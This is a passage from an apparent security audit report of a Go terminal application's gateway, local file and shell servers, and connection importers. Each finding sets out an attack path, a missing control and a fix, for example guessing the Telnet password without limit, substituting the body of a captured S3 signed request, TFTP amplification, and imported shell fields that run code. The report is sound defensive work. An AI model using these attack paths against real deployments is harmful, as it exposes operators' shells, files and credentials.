- **到达路径**：handleDeleteUser stops the worker at main.go:1417 and deletes the account at main.go:1420 but leaves gw.passwords[target] -> handleCreateUser writes the same username at main.go:1386 -> the first worker spawn for that name at main.go:296 reads the stale password through main.go:805-807 at main.go:575 -> main.go:585 passes it as UNITERM_MASTER_PASSWORD -> app.go:828-838 calls cred.Unlock with it against the surviving store under main.go:554 -> the new tenant's browser lists the deleted tenant's saved connections and credentials
- **缺失的控制**：delete(gw.passwords, target) under passwordsMu when an account is deleted; nothing purges the cache at main.go:1417-1420 (it is only ever written at main.go:1175, 1329 and 1492)
- **影响**：Another principal's stored host credentials (A1) are disclosed to whoever holds the reused username, and the removed tenant's password is retained in gateway memory for the life of the process
- **前置条件**：purge is not requested (the default) and the same username is re-created while the gateway process still runs
- **影响面**：other-users
- **修复方向**：Clear the cached password in handleDeleteUser in the same step that calls stopWorker, and refuse to create a username whose data directory still holds a credential store
- **核查理由**：handleDeleteUser stops the worker and deletes the account and optionally the data dir, but never deletes the cached password that the spawn path forwards as the master password.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-a926313606"></a>
#### X-a926313606 Login lockout is keyed only on the client-supplied username, so an unauthenticated third party can keep a named tenant locked out

- **等级**：低（`low`） · **置信**：high · **类别**：`lockout-denial-of-service` · **来源步骤**：lifecycle pass
- **位置**：`cmd/uniterm-gateway/main.go:1120`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1156 (lock checked before password verification); cmd/uniterm-gateway/main.go:1134-1136 (five failures set lockedUntil)
- **攻击者**：Unauthenticated network client that knows or guesses a tenant username
- **到达路径**：POST /api/auth/login (main.go:1145) -> logins.checkLocked(req.Username) gates the request on the account name alone (main.go:1156) -> any wrong password increments the counter for that name (main.go:1165-1166, 1120-1137) -> five failures set `lockedUntil = now + 10m` for the victim's account (main.go:1136) -> the victim's correct password is then answered 429 for ten minutes (main.go:1156-1159) -> repeating the five requests every ten minutes holds the lock indefinitely
- **缺失的控制**：The lockout decision has no source-derived key and no owner-visible or owner-releasable state, so failures from any source deny every source
- **影响**：An unauthenticated attacker denies a named tenant all access to their gateway workspace for as long as they keep sending five requests per ten minutes; no data is read, but the tenant's only entry point is unavailable.
- **前置条件**：the attacker knows or guesses a tenant username and can reach the gateway listener
- **影响面**：other-users
- **修复方向**：Keep the per-username counter but make the hard lock conditional on the source (per-username + per-RemoteAddr, or a per-source token bucket with backoff), so attempts from a different source cannot lock the owner out.
- **核查理由**：checkLocked/countFailure key the counter on the request-supplied username alone, so wrong-password posts from any source lock the real user out and are the only source of failures; the impact is temporary availability only (no data, no takeover, no persistent state), which keeps it low.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-dfeba6336b"></a>
#### F-dfeba6336b Login answers faster for unknown or disabled usernames, revealing which accounts exist

- **等级**：低（`low`） · **置信**：high · **类别**：`username-enumeration-timing` · **来源步骤**：unit review
- **位置**：`cmd/uniterm-gateway/main.go:1165`
- **二次核查**：已确认 · 证据 cmd/uniterm-gateway/main.go:1165
- **攻击者**：An unauthenticated caller (P8) who controls the username of repeated login attempts and can measure response time.
- **到达路径**：POST /api/auth/login -> handleLogin -> `if !ok || user.Disabled || !verifyPassword(...)` (main.go:1165) short-circuits for a missing or disabled account, so no bcrypt work is done (~0 ms) while a real account pays a DefaultCost bcrypt compare (~60 ms) at main.go:996 -> the response body and status are identical, so only the latency distinguishes the two cases.
- **缺失的控制**：A constant-cost comparison for accounts that do not exist or are disabled (a fixed dummy bcrypt hash).
- **影响**：The attacker learns the valid usernames of the deployment before applying the guessing that finding 1 leaves unbounded, which removes the -1 to -32 cost of guessing the name as well as the password.
- **前置条件**：network access to POST /api/auth/login and enough timing samples to separate the two latencies
- **影响面**：other-users
- **修复方向**：When the account is missing or disabled, compare the supplied password against a package-level dummy bcrypt hash and then fail, so every username costs one bcrypt verification.
- **核查理由**：`if !ok || user.Disabled || !verifyPassword(...)` short-circuits before any password work, and the response body/status are identical for both cases, so only the latency distinguishes them; no dummy-hash constant-time path exists on this route.
- **修复后验证**：`go build ./cmd/... && go vet ./cmd/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/localsrv（12 条）

<a id="f-403899c087"></a>
#### F-403899c087 FTP control connection reads an unbounded command line and spawns an unbounded number of connection goroutines

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/localsrv/ftp.go:153`
- **二次核查**：已确认 · 证据 backend/localsrv/ftp.go:65-77,135,152-153
- **攻击者**：P5 LAN peer, unauthenticated: the command loop and the goroutine are created before USER/PASS
- **到达路径**：ln.Accept() spawns one goroutine per connection with no cap (ftp.go:65-77) -> bufio.NewReader(conn).ReadString('\n') accumulates the whole line in memory until a newline arrives (ftp.go:135,153), bounded only by the 300 s read deadline (ftp.go:152)
- **缺失的控制**：No limit on the length of a control line (a bufio.Reader with a fixed size and an explicit over-long-line error is absent) and no limit on the number of concurrent control connections, while the sibling HTTP and S3 listeners get header, idle and size bounds from newLocalHTTPServer (timeouts.go:19-34).
- **影响**：A peer that sends a long stream without a newline, or opens many connections, grows the memory and goroutine count of the local backend process, which holds the credential vault and live sessions, until it is killed.
- **前置条件**：the operator has started the FTP service (port reachable from the LAN); no credentials are needed
- **影响面**：own
- **修复方向**：Read the command through a bufio.Reader of fixed size and refuse a line longer than a few kilobytes, and cap concurrent control connections in the accept loop (refuse or close beyond the cap).
- **核查理由**：handleFTPConn reads control lines with bufio.NewReader/ReadString, which has no line-length bound (the only wheel is the 300 s read deadline), and StartFTPServer starts an unbounded goroutine per accepted connection; the sibling HTTP/S3 listeners get ReadHeaderTimeout, IdleTimeout and MaxHeaderBytes from newLocalHTTPServer (timeouts.go:19-34) while the FTP loop gets none of these bounds.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-90e38d8084"></a>
#### X-90e38d8084 FTP bounds failed passwords per control connection only, so a LAN peer can guess the shared credential without limit

- **等级**：中（`medium`） · **置信**：high · **类别**：`missing-rate-limit` · **来源步骤**：entry-point pass
- **位置**：`backend/localsrv/ftp.go:213`
- **二次核查**：已确认 · 证据 backend/localsrv/ftp.go:206-219 (per-session counter, no persisted state; session created at ftp.go:104-118)
- **攻击者**：P5 LAN peer: any host that can open a TCP connection to the FTP control port the operator started (the listener binds every interface, backend/localsrv/bindhost.go:14-20 via ftp.go:50); the attacker controls repeated USER/PASS pairs
- **到达路径**：TCP connect -> ftp.go:65 ln.Accept -> ftp.go:73 handler goroutine -> handleFTPConn ftp.go:104 creates a fresh ftpSession with failedAuth=0 (ftp.go:107-118, counter declared ftp.go:95) -> PASS arm ftp.go:206-219 increments only that per-session counter (ftp.go:212), closes at 5 (ftp.go:213) after a 300 ms sleep (ftp.go:218) -> attacker opens a new control connection, which resets the counter, and repeats -> on a hit ftp.go:207-209 sets sess.authed -> RETR ftp.go:665 / STOR ftp.go:696 / DELE ftp.go:408 / RMD ftp.go:395 / RNTO ftp.go:421 operate on the whole served root
- **缺失的控制**：A failed-attempt bound that survives the connection (per peer address, plus a service-wide counter with a cooldown). The only control is the per-connection counter sess.failedAuth (ftp.go:23, 212-219); there is no per-IP or global state, and the accept loop (ftp.go:65-75) accepts connections without limit, so the 5 attempts and the 300 ms delay are per connection and parallelise freely. Same gap as the authors' siblings already reported for telnet (X-eeddbcf25c, backend/localsrv/telnet.go:124) and SSH (F-5431c31830, backend/localsrv/ssh.go:57); no peer of this service carries the cross-connection limit either, so the intent is not established by the code.
- **影响**：Offline-speed online guessing at one shared credential from the LAN; a weak human password yields read, overwrite and delete of every file in the shared directory (A2/A5 on the operator's machine), and each guess is one short TCP connection.
- **前置条件**：The operator started a non-anonymous FTP server (username+password are mandatory then) with a guessable password, and the peer can reach the port, which binds every interface.
- **影响面**：own
- **修复方向**：Move the failure count into Manager (or a package-level map) keyed on the control connection's peer address, add it to the per-connection count in the PASS arm at ftp.go:212, and while a peer is over the threshold refuse with a cooldown before the banner is written or drop the accepted connection in the loop at ftp.go:65 without entering handleFTPConn.
- **核查理由**：handleFTPConn builds a fresh ftpSession for every accepted connection, so sess.failedAuth (incremented at ftp.go:212 and compared at :213) resets with each reconnect; the package keeps no per-IP or global failure state and the accept loop has no connection cap, so the documented intent of the comment ('over one connection') does not hold across connections.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-8b5516ec09"></a>
#### F-8b5516ec09 FTP extended passive data listener binds every interface and accepts any peer

- **等级**：中（`medium`） · **置信**：high · **类别**：`unauthenticated-data-channel` · **来源步骤**：unit review
- **位置**：`backend/localsrv/ftp.go:486`
- **二次核查**：已确认 · 证据 backend/localsrv/ftp.go:486
- **攻击者**：P5 LAN peer with no FTP credentials; it only needs to reach the ephemeral port that the server opens for an authenticated (or anonymous) session
- **到达路径**：authenticated client sends EPSV -> ftpEpsv opens net.Listen("tcp", listenAddr(0)) with bindHost "" so the listener is on every interface (ftp.go:486, bindhost.go:17-25) -> the port is announced only to that client (ftp.go:493) -> openData accepts the first connection from anyone, without comparing it with sess.peerIP (ftp.go:589) -> RETR streams the file to it (ftp.go:686) or STOR writes its bytes into the shared root (ftp.go:717)
- **缺失的控制**：The passive data listener is not restricted to the control connection's peer, and its sibling ftpPasv binds 127.0.0.1 (ftp.go:470) while ftpEpsv binds all interfaces; there is no check in openData that the accepted connection comes from sess.peerIP.
- **影响**：A LAN host that connects to the passive port before the legitimate client receives the file the client is downloading, or has its own bytes written into a file in the shared root during an upload; the attacker needs no password.
- **前置条件**：An authenticated (or anonymous) client must be starting a transfer, and the attacker must connect to the freshly opened passive port before that client does; PASV binds 127.0.0.1 so a remote client has to use EPSV and expose the all-interface listener.
- **影响面**：other-users
- **修复方向**：In ftpEpsv bind the same loopback address ftpPasv uses, or, if LAN clients must be served, reject in openData any accepted connection whose remote IP does not equal sess.peerIP.
- **核查理由**：ftpEpsv opens the data listener with listenAddr(0) (all interfaces in production, bindhost.go:17-25) and openData takes the first accepted connection with no comparison against sess.peerIP, while the sibling ftpPasv binds 127.0.0.1 and PORT/EPRT does check the peer; the unauthenticated data-channel hijack is real but yields one file in transit.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-61bd2c6f6b"></a>
#### X-61bd2c6f6b S3 SigV4 verification never hashes the received body, so one captured signature authorises a different body

- **等级**：中（`medium`） · **置信**：medium · **类别**：`signature-does-not-bind-payload` · **来源步骤**：lifecycle pass
- **位置**：`backend/localsrv/s3auth.go:106`
- **二次核查**：已确认 · 证据 backend/localsrv/s3auth.go:106 with backend/localsrv/s3.go:474 (io.Copy of r.Body to the object)
- **攻击者**：A network peer that can observe one authenticated request on the shared LAN (the listener is plaintext HTTP on every interface, backend/localsrv/bindhost.go:17, and has no TLS) and can send its own request to the same port.
- **到达路径**：operator's signed PUT is observed on the wire -> the Authorization header, x-amz-date and x-amz-content-sha256 are reused verbatim, and a body of the attacker's choice is attached -> verifyS3RequestAuth takes the payload hash from the header (backend/localsrv/s3auth.go:106) and puts it into the canonical request (backend/localsrv/s3auth.go:121) without ever hashing the body, so the signature still matches (backend/localsrv/s3auth.go:137) -> handlePutObject stores the substituted body (backend/localsrv/s3.go:474). Inferred step: the substituted body must match the length the client signed, because content-length is inside SignedHeaders for real clients (modelled at backend/localsrv/s3auth_test.go:81); the signature is replayable for the whole 15-minute skew window (backend/localsrv/s3auth.go:100).
- **缺失的控制**：Recomputing SHA-256 over the request body and rejecting a mismatch with the signed X-Amz-Content-Sha256 (AWS answers XAmzContentSHA256Mismatch), and any nonce or replay state so a captured request cannot be sent again.
- **影响**：A peer that never learned the secret key can write or overwrite objects with its own bytes, and replay captured reads and deletes, inside the directory the operator published; the SigV4 gate no longer means the content was authorised.
- **前置条件**：on-path position on a plaintext session to the LAN listener and one observed signed request
- **影响面**：own
- **修复方向**：In verifyS3RequestAuth, hash the body through a reader that restores it for the handler and refuse the request when the digest differs from payloadHash (allowing only the documented STREAMING sentinel); add a short in-memory seen-signature window to reject replays.
- **核查理由**：verifyS3RequestAuth places the client-declared payload hash into the canonical request but never hashes r.Body, and handlePutObject stores whatever body arrived, so the signature does not bind the content.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-eeddbcf25c"></a>
#### X-eeddbcf25c Telnet password gate counts failures per connection only, so a LAN peer can guess the shell password without limit

- **等级**：中（`medium`） · **置信**：high · **类别**：`attempt-counter-reset-per-connection` · **来源步骤**：lifecycle pass
- **位置**：`backend/localsrv/telnet.go:124`
- **二次核查**：已确认 · 证据 backend/localsrv/telnet.go:124 (counter is a local for-loop), backend/localsrv/telnet.go:52 (goroutine per connection, no cap)
- **攻击者**：A LAN peer (P5) that can reach the Telnet port; it controls how many TCP connections it opens and the password lines it writes on each.
- **到达路径**：peer connects to the bind-every-interface listener (backend/localsrv/telnet.go:39) -> handleTelnetConn (backend/localsrv/telnet.go:99) -> three-attempt loop whose counter is a local variable of this connection (backend/localsrv/telnet.go:124) -> on match startLocalShell runs cmd.exe / $SHELL (backend/localsrv/telnet.go:151, backend/localsrv/telnet_pty_windows.go:67, backend/localsrv/telnet_pty_unix.go:58) -> operator's shell. Reconnecting resets the counter, and the accept loop (backend/localsrv/telnet.go:52) starts a goroutine per connection with no per-peer or total cap, so guesses run in parallel.
- **缺失的控制**：An attempt counter or lockout that is keyed on the peer address (or on the service as a whole) and outlives the TCP connection. telnetMaxPasswordAttempts is re-initialised inside every handleTelnetConn call and the 500 ms failure delay (backend/localsrv/telnet.go:139) is paid inside one connection only, so the limit bounds nothing across connections.
- **影响**：Unbounded online guessing of the single password that protects an unrestricted local shell on the operator's machine; a guessed password hands the peer a shell running as the operator, i.e. every file and every saved credential of that user.
- **前置条件**：The operator enabled the Telnet service (it requires a non-empty password and is off by default) and the password is guessable; the listener binds every interface (backend/localsrv/bindhost.go:17).
- **影响面**：own
- **修复方向**：Keep a manager-level map of per-peer failure counters with a lockout window (and a small global budget for the service), incremented in the same loop and consulted before the password is read; clear an entry only on a successful login so a third party cannot lock the owner out.
- **核查理由**：telnetMaxPasswordAttempts and telnetAuthFailureDelay are both per-connection locals of handleTelnetConn, and no attempt state keyed on the peer address (or on the service) exists anywhere in backend/localsrv, so the intended limit bounds nothing across reconnects.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-7a563b2805"></a>
#### F-7a563b2805 Telnet password prompt reads with no deadline, no length cap and no server-shutdown check

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/localsrv/telnet.go:356`
- **二次核查**：已确认 · 证据 backend/localsrv/telnet.go:356
- **攻击者**：P5, any host that can reach the Telnet port, sending bytes before it authenticates
- **到达路径**：telnet.go:56 ln.Accept -> telnet.go:68 handleTelnetConn -> telnet.go:126 readTelnetLine(conn, nil, ...) -> telnet.go:356 conn.Read(chunk) blocks with no deadline and no ctx check -> telnet.go:378/417 every received byte is appended to buf and to the strings.Builder b (and to pending at telnet.go:361) with no cap
- **缺失的控制**：no read deadline on conn while the password is awaited, no bound on the length of the line or of the pending IAC buffer, and no ctx.Done() test in the read loop; the sibling FTP control reader sets a 300 s deadline (ftp.go:152) and timeouts.go:19-21 states that every listener of this package carries read-side bounds
- **影响**：one unauthenticated connection parks a goroutine for as long as the peer keeps the socket open and grows its buffers without limit, so a few connections raise the memory of the local backend process until it dies (A8); a connection parked in the prompt is also not released by Stop(), because only the listener is closed (telnet.go:45-47), so the goroutines accumulate across server restarts
- **前置条件**：none
- **影响面**：other-users
- **修复方向**：set a read deadline on conn before each prompt, abort the connection once the accumulated line or pending bytes exceed a few KiB, and return from readTelnetLine when ctx is done
- **核查理由**：readTelnetLine reads with conn.Read(chunk) at telnet.go:356 with no SetReadDeadline, no cap on buf/pending/b and no ctx test, while the FTP control reader sets a 300 s deadline (ftp.go:152) and telnet's stop func closes only the listener (telnet.go:45-47); one unauthenticated connection can therefore drive the backend to OOM and survive a restart.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-a6c6784bf0"></a>
#### F-a6c6784bf0 TFTP starts one goroutine, one UDP socket and one file per request with no concurrency limit

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/localsrv/tftp.go:110`
- **二次核查**：已确认 · 证据 backend/localsrv/tftp.go:110
- **攻击者**：P5, any host that can send a UDP packet to the TFTP port; the source address is not verified, so it may also be spoofed
- **到达路径**：tftp.go:92 conn.ReadFrom -> tftp.go:110 `go func()` started for every RRQ/WRQ packet with no counter or queue -> tftp.go:175 net.ListenPacket("udp", listenAddr(0)) per request -> tftp.go:184 a 5-minute deadline, then either tftp.go:269 five 3 s retransmission waits (read) or tftp.go:329 three 10 s idle windows (write) -> tftp.go:309 os.Create leaves a file in the served root
- **缺失的控制**：no limit on the number of in-flight transfers, and therefore none on sockets, goroutines or created files
- **影响**：a flood of 60-byte packets pins one socket, one goroutine and, for a WRQ, one file per packet for 15 seconds to 5 minutes; a few thousand requests exhaust the file descriptors and memory of the local backend process (A8) and litter the served directory
- **前置条件**：none
- **影响面**：other-users
- **修复方向**：gate handleTFTPRequest behind a bounded semaphore (for example 16 in-flight transfers) and answer a request beyond the limit with an ERROR packet instead of starting a handler
- **核查理由**：tftp.go:110 starts a bare goroutine per RRQ/WRQ with no counter, queue or semaphore, tftp.go:175 opens a socket per request with a 5-minute deadline, and tftp.go:309 creates the destination file before any DATA arrives; nothing bounds concurrency, sockets or created files.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-dab9057a57"></a>
#### F-dab9057a57 NFS listener serves every LAN peer with auth.Null and stores writes in process memory without a quota

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/localsrv/nfs.go:33`
- **二次核查**：已确认 · 证据 backend/localsrv/nfs.go:33
- **攻击者**：P5 LAN peer, unauthenticated
- **到达路径**：listenAddr(cfg.Port) with bindHost "" binds every interface (nfs.go:35, bindhost.go:17-25) -> backend.New(..., auth.Null) accepts any client (nfs.go:33) -> every write lands in memfs.NewMemFS() with no size cap (nfs.go:29-33)
- **缺失的控制**：No authentication on a LAN-reachable listener and no bound on the memory the in-memory filesystem may consume; the FTP and SSH listeners at least require credentials or an explicit anonymous opt-in (ftp.go:39, ssh.go:31).
- **影响**：Any host on the LAN can write until the local backend process runs out of memory, stopping the app that holds the credential vault and live sessions; no operator file is exposed because the filesystem is memory-backed.
- **前置条件**：Operator starts the experimental NFS service and the peer can reach the port
- **影响面**：own
- **修复方向**：Track the bytes stored in the memfs instance and refuse writes beyond a fixed cap (and/or refuse the mount when the cap is reached), and document that the listener has no authentication.
- **核查理由**：nfs.go:29-35 builds memfs and passes auth.Null with no size cap, and bindhost.go:17-25 makes every listener bind all interfaces, unlike ftp.go/ssh.go which require credentials - nothing bounds how much a peer may write into the process heap.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-f7418af6c2"></a>
#### F-f7418af6c2 S3 DeleteObjects reads the whole request body into memory without a size limit

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/localsrv/s3.go:649`
- **二次核查**：已确认 · 证据 backend/localsrv/s3.go:649
- **攻击者**：P5 LAN peer reaching the S3 listener: unauthenticated in the documented anonymous mode, otherwise a client that can sign a request
- **到达路径**：POST /{bucket}?delete -> handleS3 (s3.go:198) -> handleDeleteObjects -> io.ReadAll(r.Body) (s3.go:649) with no MaxBytesReader, then xml.Unmarshal over the whole buffer (s3.go:660)
- **缺失的控制**：No bound on the request body size; newLocalHTTPServer sets ReadHeaderTimeout, IdleTimeout and MaxHeaderBytes but no body bound (timeouts.go:19-34), and handlePutObject streams its body instead of buffering it (s3.go:474).
- **影响**：A single request with a very large body grows the memory of the local backend process until it is exhausted, stopping the app that holds the credential vault and live sessions.
- **前置条件**：Operator starts the S3 service; anonymous mode or valid signing credentials
- **影响面**：own
- **修复方向**：Wrap the body in http.MaxBytesReader with a fixed cap (for example 1 MiB, the value already used for headers) before io.ReadAll at s3.go:649 and answer 400 when it is exceeded.
- **核查理由**：s3.go:649 does io.ReadAll(r.Body) with no MaxBytesReader and newLocalHTTPServer (timeouts.go:19-34) bounds only headers and idle time, so the body size of POST /{bucket}?delete is entirely peer-chosen before xml.Unmarshal runs on it.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-11cd6ff40f"></a>
#### F-11cd6ff40f SSH handshake has no deadline and the listener accepts an unbounded number of connections

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/localsrv/ssh.go:142`
- **二次核查**：已确认 · 证据 backend/localsrv/ssh.go:142
- **攻击者**：P5 LAN peer, unauthenticated
- **到达路径**：ln.Accept() registers the connection and starts a goroutine with no cap (ssh.go:109-129) -> handleSSHConn calls ssh.NewServerConn(conn, sshCfg) with no read or write deadline set on conn (ssh.go:142), so a peer that sends nothing parks the goroutine until the server is stopped
- **缺失的控制**：No handshake deadline and no limit on concurrent connections, while the HTTP and S3 listeners bound the equivalent phase with ReadHeaderTimeout and IdleTimeout (timeouts.go:19-34).
- **影响**：A peer can park an unbounded number of goroutines and buffers in the local backend process for the lifetime of the service, degrading the app that holds the credential vault and live sessions.
- **前置条件**：Operator starts the SSH/SFTP service and the peer can reach the port
- **影响面**：own
- **修复方向**：Set a read deadline on conn before ssh.NewServerConn (and clear it after the handshake), and cap the number of concurrently served connections in the accept loop.
- **核查理由**：handleSSHConn calls ssh.NewServerConn(conn, sshCfg) with no SetDeadline on the accepted conn (ssh.go:142) and the accept loop at ssh.go:109-129 spawns a goroutine per connection with no concurrency limit; only closeConns on service shutdown releases them.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-0582c7aec0"></a>
#### F-0582c7aec0 TFTP read path answers an unverified source with five full-size blocks, giving a reflection amplifier

- **等级**：低（`low`） · **置信**：medium · **类别**：`network-amplification` · **来源步骤**：unit review
- **位置**：`backend/localsrv/tftp.go:270`
- **二次核查**：已确认 · 证据 backend/localsrv/tftp.go:269-284
- **攻击者**：P5, a host that can reach the TFTP port and can spoof the source address of its packets
- **到达路径**：tftp.go:92 an RRQ from an address the server has not verified (UDP carries no proof of the source, which is a property of the network, not of this code) -> tftp.go:118 handleTFTPRequest -> tftp.go:220 the OACK goes to that address -> tftp.go:269-270 the same DATA block, up to 65464+4 bytes after the clamp at tftp.go:43, is written five times to that address with no ACK in between
- **缺失的控制**：no proof that the requesting address can receive before bulk data is sent to it, and no backoff or ceiling on the retransmissions to an address that never answers
- **影响**：a request of about 60 bytes turns into roughly 327 KB of UDP traffic aimed at the spoofed address, so the operator's host can be used to flood a third party on the LAN or beyond
- **前置条件**：The operator has started a TFTP server on a reachable interface, the requested file exists and is at least one block long, and the attacker can spoof the source address.
- **影响面**：none
- **修复方向**：send only the small OACK first and start the DATA loop after the first ACK arrives from that address, and cut the retransmissions of one block to one or two
- **核查理由**：The retransmit loop writes the identical full-size block five times to an unverified address with no backoff or ceiling, so the amplifier is real; but the finding's 65464-byte block requires an operator-configured large blksize (the negotiated size is clamped to cfg.BlockSize at :208-210, and the UI default is 8192) and each burst is spread over the 3 s ACK wait, so the effect is smaller than claimed.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-f5b9a2ad37"></a>
#### F-f5b9a2ad37 TFTP upload has no size limit, so one peer can fill the operator's disk

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/localsrv/tftp.go:392`
- **二次核查**：已确认 · 证据 backend/localsrv/tftp.go:392
- **攻击者**：P5, any host that can send a UDP packet to the TFTP port
- **到达路径**：tftp.go:331 conn.ReadFrom -> tftp.go:389 recvBlock == block -> tftp.go:392 f.Write(data) -> tftp.go:402 `written += len(data)`, a counter that is only used in the log line at tftp.go:398 and never compared with a limit; the uint16 block counter at tftp.go:318 wraps after 65535 blocks and the loop keeps accepting data
- **缺失的控制**：no maximum number of bytes for one WRQ transfer, and no check of free space
- **影响**：one unauthenticated transfer writes until the operator's disk is full (A8, and A2 for the files already in the served root, which os.Create truncates at tftp.go:309)
- **前置条件**：Operator starts the TFTP service and the peer can reach the port
- **影响面**：own
- **修复方向**：accumulate the received bytes and abort with tftpErrDiskFull once a configured maximum is reached
- **核查理由**：tftpWriteFile writes every DATA payload at tftp.go:392 and only accumulates 'written' for a log line at tftp.go:398-402, never comparing it with a limit; the uint16 block counter wraps and the loop keeps accepting blocks, so nothing ends the transfer but the peer or a full disk.
- **修复后验证**：`go test ./backend/localsrv/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/importer（9 条）

<a id="f-6fbf48f20b"></a>
#### F-6fbf48f20b NyaTerm importer stores the export's ShellPath and ShellArgs, which run on the operator's machine when the imported local connection is opened

- **等级**：高（`high`） · **置信**：medium · **类别**：`untrusted-import-executes-code` · **来源步骤**：unit review
- **位置**：`backend/importer/nyaterm.go:182`
- **二次核查**：已确认 · 证据 backend/importer/nyaterm.go:182, backend/importer/sanitize.go:11-22, backend/session/local_session_unix.go:129-153, backend/session/local_session_windows.go:300-322
- **攻击者**：P4, the author of a .nya backup file that the operator imports; they control `shell_path` and `shell_args` of every `local_terminal` entry inside the decrypted snapshot
- **到达路径**：attacker `sessions.connections[].shell_path` / `shell_args` -> backend/importer/nyaterm.go:180-182 copies them into ConnectionConfig for type `local` -> app.go:1893 `importer.SanitizeImported` clears only PostLoginScript, PostLoginExpectSteps and X11DesktopCustomCmd and keeps ShellPath (backend/importer/sanitize.go:11-20) -> app.go:1894 MergeImported stores the record -> (inferred: the operator opens that connection from the list, which is the normal UI action) -> backend/session/local_session_unix.go:129 `shell := config.ShellPath` and :154 `exec.Command(shell, append(loginShellArgs(shell), splitShellArgs(config.ShellArgs)...)...)` -> pty.Start
- **缺失的控制**：No control strips the local-shell launch fields on the import path: the NyaTerm parser copies them verbatim and the shared sanitizer that is meant to enforce S8-I1 leaves ShellPath and ShellArgs untouched. The connection form shows the shell only after the connection is edited, not before it is opened.
- **影响**：Opening the imported connection, whose name is also attacker-chosen, executes an attacker-chosen program with attacker-chosen arguments as the operator, with no confirmation and no allowlist (assets A5, A2, A1).
- **前置条件**：The operator imports the attacker's file (SanitizeImported runs in ApplyImport) and then opens the resulting `local` connection — the normal use of the import feature; an executable shell path exists on the host.
- **影响面**：other-users
- **修复方向**：In backend/importer/nyaterm.go:182 import `local_terminal` entries with empty ShellPath/ShellArgs (the default shell is used, as for the MobaXterm `local` type at mobaxterm.go:116), or add ShellPath/ShellArgs to the fields SanitizeImported clears so the same rule holds for every importer.
- **核查理由**：SanitizeImported clears only the three named fields, nyaterm.go copies `shell_args` verbatim, and local_session_unix.go:153 puts `splitShellArgs(config.ShellArgs)` into `exec.Command`; the sanitizer's written rationale covers only `shellPath` ("visible in the connection form; elevated spawning is constrained by the admin broker's shell allowlist") and says nothing about shell args, and no such allowlist exists — local_admin_windows.go relays the command line the app sends and a non-admin shell has no broker at all. ShellPath alone is the weak half of the pair; ShellArgs is the payload carrier,
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-862ab48a0d"></a>
#### F-862ab48a0d Imported connections keep ShellPath/ShellArgs, so a crafted .utm runs a local command when the connection is opened

- **等级**：高（`high`） · **置信**：high · **类别**：`code-execution-via-imported-config` · **来源步骤**：unit review
- **位置**：`backend/importer/sanitize.go:16`
- **二次核查**：已确认 · 证据 backend/importer/sanitize.go:14-22; app.go:1893; backend/importer/uniterm.go:197-206; backend/session/local_session_unix.go:129-153
- **攻击者**：P4, the author of a connection export file (.utm own format) that the operator imports; the file controls Type, ShellPath and ShellArgs of every connection record
- **到达路径**：backend/importer/uniterm.go:197-206 copies each ConnectionConfig from the file verbatim (Type, ShellPath, ShellArgs, Cwd) -> app.go:1893 ApplyImport calls importer.SanitizeImported, which clears only PostLoginScript, PostLoginExpectSteps and X11DesktopCustomCmd (backend/importer/sanitize.go:16-22) -> backend/importer/group.go:87-91 merges the record into the store unchanged -> app_terminal.go:43 CreateSession("local", config) has no prompt or allow-list -> backend/session/local_session_unix.go:129-153 exec.Command(config.ShellPath, ...splitShellArgs(config.ShellArgs)) (Windows: backend/session/local_session_windows.go:214-326, buildCommandLine at :565)
- **缺失的控制**：SanitizeImported does not clear or gate the local-terminal execution fields (Type local/local-file/wsl-file, ShellPath, ShellArgs, Cwd), although they execute with no further confirmation the moment the connection is opened; the only fields it treats as dangerous are the post-login and X11 ones
- **影响**：A connection that looks like an ordinary imported host entry starts an arbitrary program, with arbitrary arguments, as the operator on the operator's machine (W9: imported configuration executing code when a connection is opened; assets A5 and A2)
- **前置条件**：The operator imports the crafted export and opens the imported connection (W9's default scenario).
- **影响面**：own
- **修复方向**：In SanitizeImported also blank c.ShellPath, c.ShellArgs and c.Cwd, and either drop connections whose Type is local/local-file/wsl-file or reset them to a non-executing type; the comment's claim that elevated spawning is constrained by the admin broker covers only admin:// shells on Windows and not the plain exec.Command path
